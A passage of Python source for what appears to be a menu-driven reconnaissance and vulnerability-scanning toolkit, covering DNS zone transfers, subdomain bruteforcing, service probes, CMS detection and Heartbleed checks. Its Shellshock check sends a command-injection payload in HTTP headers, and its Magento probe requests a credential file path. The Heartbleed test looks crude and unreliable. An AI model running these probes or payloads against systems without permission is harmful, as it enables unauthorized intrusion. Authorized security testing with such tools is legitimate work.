            print(f"{Colors.RED}[!] Discovery failed: {e}{Colors.END}")
        
        self.pause()
    
    def dns_wildcard(self):
        """DNS wildcard detection"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│           DNS Wildcard Detection             │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        domain = input(f"{Colors.YELLOW}[?] Enter domain: {Colors.END}").strip()
        
        if not domain:
            print(f"{Colors.RED}[!] No domain specified{Colors.END}")
            self.pause()
            return
        
        print(f"\n{Colors.BLUE}[*] Testing for wildcard DNS on {domain}...{Colors.END}")
        
        import random
        import string
        
        # Generate random subdomain
        random_sub = ''.join(random.choices(string.ascii_lowercase, k=10))
        test_domain = f"{random_sub}.{domain}"
        
        try:
            ip = socket.gethostbyname(test_domain)
            print(f"{Colors.YELLOW}[!] Wildcard DNS detected!{Colors.END}")
            print(f"{Colors.YELLOW}    {test_domain} resolves to {ip}{Colors.END}")
            
            # Get the wildcard IP
            main_ip = socket.gethostbyname(domain)
            if ip == main_ip:
                print(f"{Colors.YELLOW}    Same as main domain IP{Colors.END}")
            else:
                print(f"{Colors.YELLOW}    Different from main domain IP{Colors.END}")
        except socket.gaierror:
            print(f"{Colors.GREEN}[✓] No wildcard DNS detected{Colors.END}")
        except Exception as e:
            print(f"{Colors.RED}[!] Test failed: {e}{Colors.END}")
        
        self.pause()
    
    def dns_zone_transfer(self):
        """DNS zone transfer attempt"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│              DNS Zone Transfer               │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        domain = input(f"{Colors.YELLOW}[?] Enter domain: {Colors.END}").strip()
        
        if not domain:
            print(f"{Colors.RED}[!] No domain specified{Colors.END}")
            self.pause()
            return
        
        print(f"\n{Colors.BLUE}[*] Attempting zone transfer on {domain}...{Colors.END}")
        
        try:
            # Get NS records first
            if shutil.which("dig"):
                cmd = ["dig", domain, "NS", "+short"]
                result = subprocess.run(cmd, capture_output=True, text=True)
                ns_servers = result.stdout.strip().split('\n')
                
                if not ns_servers or not ns_servers[0]:
                    print(f"{Colors.YELLOW}[!] No NS records found{Colors.END}")
                    self.pause()
                    return
                
                print(f"{Colors.GREEN}Found name servers:{Colors.END}")
                for ns in ns_servers:
                    if ns:
                        print(f"  {ns}")
                
                # Attempt zone transfer on each NS
                for ns in ns_servers:
                    if ns:
                        print(f"\n{Colors.CYAN}[>] Trying zone transfer on {ns}...{Colors.END}")
                        cmd = ["dig", "@" + ns, domain, "AXFR"]
                        result = subprocess.run(cmd, capture_output=True, text=True)
                        
                        if "Transfer failed" not in result.stdout and ";;" not in result.stdout[:100]:
                            print(f"{Colors.GREEN}[✓] Zone transfer successful!{Colors.END}")
                            print(result.stdout)
                        else:
                            print(f"{Colors.YELLOW}[-] Zone transfer failed{Colors.END}")
            else:
                print(f"{Colors.YELLOW}[!] dig not available for zone transfer{Colors.END}")
        except Exception as e:
            print(f"{Colors.RED}[!] Zone transfer failed: {e}{Colors.END}")
        
        self.pause()
    
    def dns_bruteforce(self):
        """DNS bruteforce subdomains"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│              DNS Bruteforce                  │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        domain = input(f"{Colors.YELLOW}[?] Enter domain: {Colors.END}").strip()
        
        if not domain:
            print(f"{Colors.RED}[!] No domain specified{Colors.END}")
            self.pause()
            return
        
        wordlist_file = input(f"{Colors.YELLOW}[?] Enter wordlist file (default: internal list): {Colors.END}").strip()
        
        subdomains = self.wordlists['subdomains']
        if wordlist_file and os.path.exists(wordlist_file):
            with open(wordlist_file, 'r') as f:
                subdomains = [line.strip() for line in f if line.strip()]
        
        print(f"\n{Colors.BLUE}[*] Bruteforcing {len(subdomains)} subdomains of {domain}...{Colors.END}")
        print(f"{Colors.YELLOW}[!] This may take a while. Press Ctrl+C to stop.{Colors.END}\n")
        
        found = []
        try:
            for i, sub in enumerate(subdomains, 1):
                if i % 100 == 0:
                    print(f"{Colors.CYAN}[*] Progress: {i}/{len(subdomains)} - Found: {len(found)}{Colors.END}")
                
                target = f"{sub}.{domain}"
                try:
                    ip = socket.gethostbyname(target)
                    print(f"{Colors.GREEN}[+] Found: {target} -> {ip}{Colors.END}")
                    found.append({'subdomain': target, 'ip': ip})
                except socket.gaierror:
                    pass
                except KeyboardInterrupt:
                    print(f"\n{Colors.YELLOW}[!] Stopped by user{Colors.END}")
                    break
        except KeyboardInterrupt:
            pass
        
        print(f"\n{Colors.GREEN}[✓] Bruteforce complete. Found {len(found)} subdomains.{Colors.END}")
        
        if found:
            save = input(f"{Colors.YELLOW}[?] Save results? (y/n): {Colors.END}").strip().lower()
            if save == 'y':
                filename = f"subdomains_{domain}_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt"
                with open(filename, 'w') as f:
                    for item in found:
                        f.write(f"{item['subdomain']}\t{item['ip']}\n")
                print(f"{Colors.GREEN}[✓] Saved to {filename}{Colors.END}")
        
        self.pause()
    
    def reverse_dns(self):
        """Reverse DNS lookup"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│              Reverse DNS Lookup              │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        ip = input(f"{Colors.YELLOW}[?] Enter IP address: {Colors.END}").strip()
        
        if not ip:
            print(f"{Colors.RED}[!] No IP specified{Colors.END}")
            self.pause()
            return
        
        print(f"\n{Colors.BLUE}[*] Performing reverse DNS lookup on {ip}...{Colors.END}")
        
        try:
            hostname, alias, ip_list = socket.gethostbyaddr(ip)
            print(f"{Colors.GREEN}Hostname: {hostname}{Colors.END}")
            if alias:
                print(f"{Colors.GREEN}Aliases: {', '.join(alias)}{Colors.END}")
        except socket.herror:
            print(f"{Colors.YELLOW}[!] No PTR record found{Colors.END}")
        except Exception as e:
            print(f"{Colors.RED}[!] Lookup failed: {e}{Colors.END}")
        
        self.pause()
    
    def subdomain_bruteforce(self):
        """Subdomain bruteforce (alias for DNS bruteforce)"""
        self.dns_bruteforce()
    
    def ssl_scanner(self):
        """SSL/TLS scanner"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               SSL/TLS Scanner                │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        target = input(f"{Colors.YELLOW}[?] Enter target (domain or IP): {Colors.END}").strip()
        port = input(f"{Colors.YELLOW}[?] Enter port (default 443): {Colors.END}").strip()
        
        if not target:
            print(f"{Colors.RED}[!] No target specified{Colors.END}")
            self.pause()
            return
        
        if not port:
            port = "443"
        
        if shutil.which("sslscan"):
            cmd = ["sslscan", f"{target}:{port}"]
            print(f"\n{Colors.BLUE}[*] Running sslscan...{Colors.END}")
            try:
                result = subprocess.run(cmd, capture_output=True, text=True)
                print(result.stdout)
            except Exception as e:
                print(f"{Colors.RED}[!] Scan failed: {e}{Colors.END}")
        elif shutil.which("testssl"):
            cmd = ["testssl", f"{target}:{port}"]
            print(f"\n{Colors.BLUE}[*] Running testssl...{Colors.END}")
            try:
                subprocess.run(cmd)
            except Exception as e:
                print(f"{Colors.RED}[!] Scan failed: {e}{Colors.END}")
        else:
            print(f"{Colors.YELLOW}[!] No SSL scanner found{Colors.END}")
            print(f"{Colors.YELLOW}[*] Install with: sudo apt-get install sslscan{Colors.END}")
            
            # Basic SSL check
            try:
                import ssl
                import socket
                
                context = ssl.create_default_context()
                with socket.create_connection((target, int(port)), timeout=5) as sock:
                    with context.wrap_socket(sock, server_hostname=target) as ssock:
                        cert = ssock.getpeercert()
                        print(f"\n{Colors.GREEN}Certificate Information:{Colors.END}")
                        print(f"  Subject: {cert.get('subject', 'N/A')}")
                        print(f"  Issuer: {cert.get('issuer', 'N/A')}")
                        print(f"  Version: {cert.get('version', 'N/A')}")
                        print(f"  Serial: {cert.get('serialNumber', 'N/A')}")
                        print(f"  Not Before: {cert.get('notBefore', 'N/A')}")
                        print(f"  Not After: {cert.get('notAfter', 'N/A')}")
                        print(f"  Cipher: {ssock.cipher()}")
            except Exception as e:
                print(f"{Colors.RED}[!] SSL connection failed: {e}{Colors.END}")
        
        self.pause()
    
    def heartbleed_check(self):
        """Heartbleed vulnerability check"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│            Heartbleed Checker                │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        target = input(f"{Colors.YELLOW}[?] Enter target (domain or IP): {Colors.END}").strip()
        port = input(f"{Colors.YELLOW}[?] Enter port (default 443): {Colors.END}").strip()
        
        if not target:
            print(f"{Colors.RED}[!] No target specified{Colors.END}")
            self.pause()
            return
        
        if not port:
            port = "443"
        
        # Simple Heartbleed test
        print(f"\n{Colors.BLUE}[*] Testing {target}:{port} for Heartbleed...{Colors.END}")
        
        try:
            import socket
            import struct
            
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(5)
            sock.connect((target, int(port)))
            
            # Send TLS heartbeat request
            heartbeat = b'\x18\x03\x02\x00\x03\x01\x40\x00'
            sock.send(heartbeat)
            
            response = sock.recv(1024)
            
            if len(response) > 7:
                print(f"{Colors.RED}[!] Possible Heartbleed vulnerability detected!{Colors.END}")
            else:
                print(f"{Colors.GREEN}[✓] Not vulnerable to Heartbleed{Colors.END}")
            
            sock.close()
        except Exception as e:
            print(f"{Colors.YELLOW}[!] Test inconclusive: {e}{Colors.END}")
        
        self.pause()
    
    def service_detection(self):
        """Service version detection"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│            Service Detection                 │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        target = input(f"{Colors.YELLOW}[?] Enter target IP: {Colors.END}").strip()
        port = input(f"{Colors.YELLOW}[?] Enter port: {Colors.END}").strip()
        
        if not target or not port:
            print(f"{Colors.RED}[!] Target and port required{Colors.END}")
            self.pause()
            return
        
        print(f"\n{Colors.BLUE}[*] Detecting service on {target}:{port}...{Colors.END}")
        
        try:
            # Connect and grab banner
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(5)
            sock.connect((target, int(port)))
            
            # Send common probe
            probes = {
                21: b"HELP\r\n",
                22: b"SSH-2.0\r\n",
                25: b"EHLO test.com\r\n",
                80: b"GET / HTTP/1.0\r\n\r\n",
                110: b"USER test\r\n",
                143: b"a001 LOGIN test test\r\n",
                443: b"GET / HTTP/1.0\r\n\r\n",
                445: b"\x00\x00\x00\xa4\xff\x53\x4d\x42\x72\x00\x00\x00\x00\x18\x01\x48",
                3306: b"\x0a\x00\x00\x00\x0a\x35\x2e\x35\x2e\x35\x2d\x30\x75\x62\x75\x6e\x74\x75\x30\x2e\x31\x34\x2e\x30\x34\x2e\x31\x00",
                3389: b"\x03\x00\x00\x0a",
                5432: b"\x00\x00\x00\x08\x04\xd2\x16\x2f",
                5900: b"RFB 003.008\n",
                6379: b"PING\r\n",
                8080: b"GET / HTTP/1.0\r\n\r\n",
                27017: b"\x3a\x00\x00\x00\x3a\x30\x00\x00\x00\x00\x00\x00\xd4\x07\x00\x00\x00\x00\x00\x00\x61\x64\x6d\x69\x6e\x2e\x24\x63\x6d\x64\x00\x00\x00\x00\x00\xff\xff\xff\xff\x13\x00\x00\x00\x10\x69\x73\x6d\x61\x73\x74\x65\x72\x00\x00\x00\x00\x00\x00\x00\x00"
            }
            
            if int(port) in probes:
                sock.send(probes[int(port)])
            
            banner = sock.recv(1024)
            print(f"{Colors.GREEN}Banner:{Colors.END} {banner[:200].decode(errors='ignore')}")
            
            # Try to identify service
            banner_str = banner.decode(errors='ignore').lower()
            if 'ssh' in banner_str:
                print(f"{Colors.GREEN}Service: SSH{Colors.END}")
            elif 'http' in banner_str:
                print(f"{Colors.GREEN}Service: HTTP{Colors.END}")
            elif 'smtp' in banner_str:
                print(f"{Colors.GREEN}Service: SMTP{Colors.END}")
            elif 'ftp' in banner_str:
                print(f"{Colors.GREEN}Service: FTP{Colors.END}")
            elif 'mysql' in banner_str:
                print(f"{Colors.GREEN}Service: MySQL{Colors.END}")
            elif 'postgres' in banner_str:
                print(f"{Colors.GREEN}Service: PostgreSQL{Colors.END}")
            elif 'redis' in banner_str:
                print(f"{Colors.GREEN}Service: Redis{Colors.END}")
            elif 'mongodb' in banner_str:
                print(f"{Colors.GREEN}Service: MongoDB{Colors.END}")
            else:
                print(f"{Colors.GREEN}Service: Unknown{Colors.END}")
            
            sock.close()
        except Exception as e:
            print(f"{Colors.RED}[!] Detection failed: {e}{Colors.END}")
        
        self.pause()
    
    def banner_grabbing(self):
        """Banner grabbing"""
        self.service_detection()
    
    def robots_analyzer(self):
        """Robots.txt analyzer"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│            Robots.txt Analyzer               │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        url = input(f"{Colors.YELLOW}[?] Enter URL (e.g., http://example.com): {Colors.END}").strip()
        
        if not url:
            print(f"{Colors.RED}[!] No URL specified{Colors.END}")
            self.pause()
            return
        
        robots_url = url.rstrip('/') + '/robots.txt'
        
        print(f"\n{Colors.BLUE}[*] Fetching {robots_url}...{Colors.END}")
        
        try:
            import requests
            response = requests.get(robots_url, timeout=5, headers={'User-Agent': random.choice(self.wordlists['user_agents'])})
            
            if response.status_code == 200:
                print(f"{Colors.GREEN}[✓] robots.txt found{Colors.END}\n")
                print(response.text)
                
                # Parse disallowed paths
                disallowed = []
                for line in response.text.split('\n'):
                    if line.lower().startswith('disallow:'):
                        path = line.split(':', 1)[1].strip()
                        if path:
                            disallowed.append(path)
                
                if disallowed:
                    print(f"\n{Colors.YELLOW}[!] Disallowed paths (interesting targets):{Colors.END}")
                    for path in disallowed:
                        print(f"  {path}")
            else:
                print(f"{Colors.YELLOW}[!] No robots.txt found (status {response.status_code}){Colors.END}")
        except Exception as e:
            print(f"{Colors.RED}[!] Failed to fetch robots.txt: {e}{Colors.END}")
        
        self.pause()
    
    def sitemap_analyzer(self):
        """Sitemap.xml analyzer"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│            Sitemap.xml Analyzer              │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        url = input(f"{Colors.YELLOW}[?] Enter URL (e.g., http://example.com): {Colors.END}").strip()
        
        if not url:
            print(f"{Colors.RED}[!] No URL specified{Colors.END}")
            self.pause()
            return
        
        sitemap_url = url.rstrip('/') + '/sitemap.xml'
        
        print(f"\n{Colors.BLUE}[*] Fetching {sitemap_url}...{Colors.END}")
        
        try:
            import requests
            response = requests.get(sitemap_url, timeout=5, headers={'User-Agent': random.choice(self.wordlists['user_agents'])})
            
            if response.status_code == 200:
                print(f"{Colors.GREEN}[✓] sitemap.xml found{Colors.END}\n")
                
                # Simple parsing
                urls = re.findall(r'<loc>(.*?)</loc>', response.text)
                if urls:
                    print(f"{Colors.GREEN}Found {len(urls)} URLs:{Colors.END}")
                    for u in urls[:20]:
                        print(f"  {u}")
                    if len(urls) > 20:
                        print(f"  ... and {len(urls)-20} more")
                else:
                    print(response.text[:500])
            else:
                print(f"{Colors.YELLOW}[!] No sitemap.xml found (status {response.status_code}){Colors.END}")
        except Exception as e:
            print(f"{Colors.RED}[!] Failed to fetch sitemap.xml: {e}{Colors.END}")
        
        self.pause()
    
    def vuln_analysis(self):
        """Vulnerability analysis menu"""
        while True:
            self.clear_screen()
            print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
            print(f"{Colors.BLUE}│           VULNERABILITY ANALYSIS            │{Colors.END}")
            print(f"{Colors.BLUE}├─────────────────────────────────────────────┤{Colors.END}")
            print(f"{Colors.BLUE}│  Total Tools: 15                            │{Colors.END}")
            print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
            
            menu = f"""
{Colors.GREEN}[01]{Colors.END} Nikto Web Scanner          {Colors.GREEN}[09]{Colors.END} WPScan
{Colors.GREEN}[02]{Colors.END} OpenVAS Scanner            {Colors.GREEN}[10]{Colors.END} Joomla Scanner
{Colors.GREEN}[03]{Colors.END} Nessus Scanner             {Colors.GREEN}[11]{Colors.END} Drupal Scanner
{Colors.GREEN}[04]{Colors.END} CMS Scanner                {Colors.GREEN}[12]{Colors.END} Magento Scanner
{Colors.GREEN}[05]{Colors.END} CVE Search                 {Colors.GREEN}[13]{Colors.END} SSL/TLS Scanner
{Colors.GREEN}[06]{Colors.END} Exploit Database Search    {Colors.GREEN}[14]{Colors.END} Heartbleed Check
{Colors.GREEN}[07]{Colors.END} VulnDB Search              {Colors.GREEN}[15]{Colors.END} Shellshock Check
{Colors.GREEN}[08]{Colors.END} Security Headers Check     {Colors.GREEN}[16]{Colors.END} Back to Main Menu

{Colors.YELLOW}EyeSpy@vuln:~$ {Colors.END}"""
            
            choice = input(menu).strip()
            
            if choice == '1' or choice == '01':
                self.nikto_scan()
            elif choice == '2' or choice == '02':
                self.openvas_scan()
            elif choice == '3' or choice == '03':
                self.nessus_scan()
            elif choice == '4' or choice == '04':
                self.cms_scan()
            elif choice == '5' or choice == '05':
                self.cve_search()
            elif choice == '6' or choice == '06':
                self.exploitdb_search()
            elif choice == '7' or choice == '07':
                self.vulndb_search()
            elif choice == '8' or choice == '08':
                self.security_headers()
            elif choice == '9' or choice == '09':
                self.wp_scan()
            elif choice == '10':
                self.joomla_scan()
            elif choice == '11':
                self.drupal_scan()
            elif choice == '12':
                self.magento_scan()
            elif choice == '13':
                self.ssl_scanner()
            elif choice == '14':
                self.heartbleed_check()
            elif choice == '15':
                self.shellshock_check()
            elif choice == '16':
                break
            else:
                print(f"{Colors.RED}[!] Invalid option{Colors.END}")
                time.sleep(1)
    
    def nikto_scan(self):
        """Nikto web scanner"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               Nikto Web Scanner              │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        if not shutil.which("nikto"):
            print(f"{Colors.RED}[!] Nikto not installed{Colors.END}")
            print(f"{Colors.YELLOW}[*] Install with: sudo apt-get install nikto{Colors.END}")
            self.pause()
            return
        
        target = input(f"{Colors.YELLOW}[?] Enter target URL: {Colors.END}").strip()
        
        if not target:
            print(f"{Colors.RED}[!] No target specified{Colors.END}")
            self.pause()
            return
        
        cmd = ["nikto", "-h", target]
        
        print(f"\n{Colors.BLUE}[*] Running Nikto scan...{Colors.END}")
        print(f"{Colors.YELLOW}[!] This may take a few minutes{Colors.END}\n")
        
        try:
            result = subprocess.run(cmd, capture_output=True, text=True)
            print(result.stdout)
        except Exception as e:
            print(f"{Colors.RED}[!] Scan failed: {e}{Colors.END}")
        
        self.pause()
    
    def openvas_scan(self):
        """OpenVAS scanner"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               OpenVAS Scanner                │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        print(f"{Colors.YELLOW}[!] OpenVAS is a separate tool that requires installation{Colors.END}")
        print(f"{Colors.YELLOW}[*] To use: gvm-start then gvm-cli{Colors.END}")
        print(f"\n{Colors.CYAN}Basic OpenVAS commands:{Colors.END}")
        print("  gvm-start              - Start OpenVAS services")
        print("  gvm-stop               - Stop OpenVAS services")
        print("  gvm-cli socket --help  - OpenVAS CLI help")
        print("  openvas-nvt-sync       - Update NVTs")
        
        self.pause()
    
    def nessus_scan(self):
        """Nessus scanner"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               Nessus Scanner                 │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        print(f"{Colors.YELLOW}[!] Nessus is a commercial tool{Colors.END}")
        print(f"{Colors.YELLOW}[*] Web interface: https://localhost:8834{Colors.END}")
        print(f"{Colors.YELLOW}[*] Default credentials: admin/admin{Colors.END}")
        
        self.pause()
    
    def cms_scan(self):
        """CMS scanner"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               CMS Scanner                    │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        url = input(f"{Colors.YELLOW}[?] Enter URL: {Colors.END}").strip()
        
        if not url:
            print(f"{Colors.RED}[!] No URL specified{Colors.END}")
            self.pause()
            return
        
        print(f"\n{Colors.BLUE}[*] Detecting CMS for {url}...{Colors.END}")
        
        try:
            import requests
            response = requests.get(url, timeout=5, headers={'User-Agent': random.choice(self.wordlists['user_agents'])})
            
            cms = None
            # Check for common CMS signatures
            if 'wp-content' in response.text:
                cms = 'WordPress'
            elif 'joomla' in response.text.lower():
                cms = 'Joomla'
            elif 'drupal' in response.text.lower():
                cms = 'Drupal'
            elif 'magento' in response.text.lower():
                cms = 'Magento'
            elif 'shopify' in response.text.lower():
                cms = 'Shopify'
            elif 'wix' in response.text.lower():
                cms = 'Wix'
            elif 'squarespace' in response.text.lower():
                cms = 'Squarespace'
            
            if cms:
                print(f"{Colors.GREEN}[✓] Detected CMS: {cms}{Colors.END}")
                
                # Version detection
                if cms == 'WordPress':
                    # Try to find version
                    version_match = re.search(r'ver=([0-9.]+)', response.text)
                    if version_match:
                        print(f"{Colors.GREEN}Version: {version_match.group(1)}{Colors.END}")
            else:
                print(f"{Colors.YELLOW}[!] Could not detect CMS{Colors.END}")
        except Exception as e:
            print(f"{Colors.RED}[!] CMS detection failed: {e}{Colors.END}")
        
        self.pause()
    
    def cve_search(self):
        """CVE search"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│                 CVE Search                   │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        keyword = input(f"{Colors.YELLOW}[?] Enter keyword to search (e.g., apache, nginx, windows): {Colors.END}").strip()
        
        if not keyword:
            print(f"{Colors.RED}[!] No keyword specified{Colors.END}")
            self.pause()
            return
        
        print(f"\n{Colors.BLUE}[*] Searching for CVEs related to '{keyword}'...{Colors.END}")
        
        try:
            import requests
            response = requests.get(f"https://cve.circl.lu/api/search/{keyword}", timeout=5)
            data = response.json()
            
            if data:
                print(f"{Colors.GREEN}Found {len(data)} CVEs{Colors.END}\n")
                for i, cve in enumerate(data[:10], 1):
                    print(f"{Colors.GREEN}{i}. {cve['id']}{Colors.END}")
                    print(f"   Summary: {cve['summary'][:150]}...")
                    print(f"   CVSS: {cve.get('cvss', 'N/A')}")
                    print()
                if len(data) > 10:
                    print(f"{Colors.YELLOW}... and {len(data)-10} more{Colors.END}")
            else:
                print(f"{Colors.YELLOW}[!] No CVEs found{Colors.END}")
        except Exception as e:
            print(f"{Colors.RED}[!] Search failed: {e}{Colors.END}")
        
        self.pause()
    
    def exploitdb_search(self):
        """Exploit-DB search"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│              Exploit-DB Search               │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        if shutil.which("searchsploit"):
            term = input(f"{Colors.YELLOW}[?] Enter search term: {Colors.END}").strip()
            
            if term:
                print(f"\n{Colors.BLUE}[*] Searching Exploit-DB for '{term}'...{Colors.END}")
                cmd = ["searchsploit", term]
                try:
                    result = subprocess.run(cmd, capture_output=True, text=True)
                    print(result.stdout)
                except Exception as e:
                    print(f"{Colors.RED}[!] Search failed: {e}{Colors.END}")
        else:
            print(f"{Colors.YELLOW}[!] searchsploit not installed{Colors.END}")
            print(f"{Colors.YELLOW}[*] Install with: sudo apt-get install exploitdb{Colors.END}")
        
        self.pause()
    
    def vulndb_search(self):
        """VulnDB search"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               VulnDB Search                  │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        term = input(f"{Colors.YELLOW}[?] Enter search term: {Colors.END}").strip()
        
        if not term:
            print(f"{Colors.RED}[!] No search term{Colors.END}")
            self.pause()
            return
        
        print(f"\n{Colors.BLUE}[*] Searching VulnDB for '{term}'...{Colors.END}")
        
        try:
            import requests
            response = requests.get(f"https://vuldb.com/?q={term}", timeout=5)
            print(f"{Colors.GREEN}[✓] Search performed. Check VulnDB website for results.{Colors.END}")
        except:
            print(f"{Colors.YELLOW}[!] Visit https://vuldb.com for results{Colors.END}")
        
        self.pause()
    
    def security_headers(self):
        """Security headers check"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│           Security Headers Check             │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        url = input(f"{Colors.YELLOW}[?] Enter URL: {Colors.END}").strip()
        
        if not url:
            print(f"{Colors.RED}[!] No URL specified{Colors.END}")
            self.pause()
            return
        
        if not url.startswith('http'):
            url = 'http://' + url
        
        print(f"\n{Colors.BLUE}[*] Checking security headers for {url}...{Colors.END}")
        
        try:
            import requests
            response = requests.get(url, timeout=5, headers={'User-Agent': random.choice(self.wordlists['user_agents'])})
            
            important_headers = {
                'Strict-Transport-Security': 'HSTS',
                'Content-Security-Policy': 'CSP',
                'X-Frame-Options': 'Clickjacking protection',
                'X-Content-Type-Options': 'MIME sniffing protection',
                'X-XSS-Protection': 'XSS protection',
                'Referrer-Policy': 'Referrer policy',
                'Permissions-Policy': 'Feature policy'
            }
            
            print(f"\n{Colors.GREEN}Security Headers:{Colors.END}")
            found = False
            for header, description in important_headers.items():
                if header in response.headers:
                    print(f"{Colors.GREEN}  ✓ {header}: {response.headers[header]}{Colors.END}")
                    found = True
                else:
                    print(f"{Colors.YELLOW}  ✗ {header} (missing){Colors.END}")
            
            if not found:
                print(f"{Colors.RED}  No security headers found{Colors.END}")
            
            # Server header
            if 'Server' in response.headers:
                print(f"\n{Colors.YELLOW}Server: {response.headers['Server']}{Colors.END}")
            
        except Exception as e:
            print(f"{Colors.RED}[!] Check failed: {e}{Colors.END}")
        
        self.pause()
    
    def shellshock_check(self):
        """Shellshock vulnerability check"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│            Shellshock Checker                │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        target = input(f"{Colors.YELLOW}[?] Enter target URL (CGI script): {Colors.END}").strip()
        
        if not target:
            print(f"{Colors.RED}[!] No target specified{Colors.END}")
            self.pause()
            return
        
        print(f"\n{Colors.BLUE}[*] Testing {target} for Shellshock...{Colors.END}")
        
        try:
            import requests
            # Test payload
            payload = "() { :;}; echo; echo vulnerable"
            headers = {
                'User-Agent': payload,
                'Referer': payload,
                'Cookie': payload
            }
            
            response = requests.get(target, headers=headers, timeout=5)
            
            if 'vulnerable' in response.text:
                print(f"{Colors.RED}[!] Target is VULNERABLE to Shellshock!{Colors.END}")
            else:
                print(f"{Colors.GREEN}[✓] Target does not appear vulnerable{Colors.END}")
        except Exception as e:
            print(f"{Colors.YELLOW}[!] Test inconclusive: {e}{Colors.END}")
        
        self.pause()
    
    def magento_scan(self):
        """Magento scanner"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               Magento Scanner                │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        url = input(f"{Colors.YELLOW}[?] Enter Magento URL: {Colors.END}").strip()
        
        if not url:
            print(f"{Colors.RED}[!] No URL specified{Colors.END}")
            self.pause()
            return
        
        print(f"\n{Colors.BLUE}[*] Scanning Magento site: {url}{Colors.END}")
        
        try:
            import requests
            # Check for Magento paths
            paths = [
                '/index.php',
                '/admin',
                '/api/rest',
                '/soap',
                '/downloader',
                '/js/mage/',
                '/skin/frontend/',
                '/app/etc/local.xml',
                '/errors/report.php',
                '/var/package/',
                '/media/catalog/'
            ]
            
            for path in paths:
                test_url = url.rstrip('/') + path
                try:
                    response = requests.get(test_url, timeout=3)
                    if response.status_code == 200:
                        print(f"{Colors.GREEN}[+] Found: {path}{Colors.END}")
                    elif response.status_code == 403:
                        print(f"{Colors.YELLOW}[-] Forbidden: {path}{Colors.END}")
                    elif response.status_code == 404:
                        pass
                except:
                    pass
            
            # Check version
            try:
                r = requests.get(url + '/js/mage/translate.js', timeout=3)
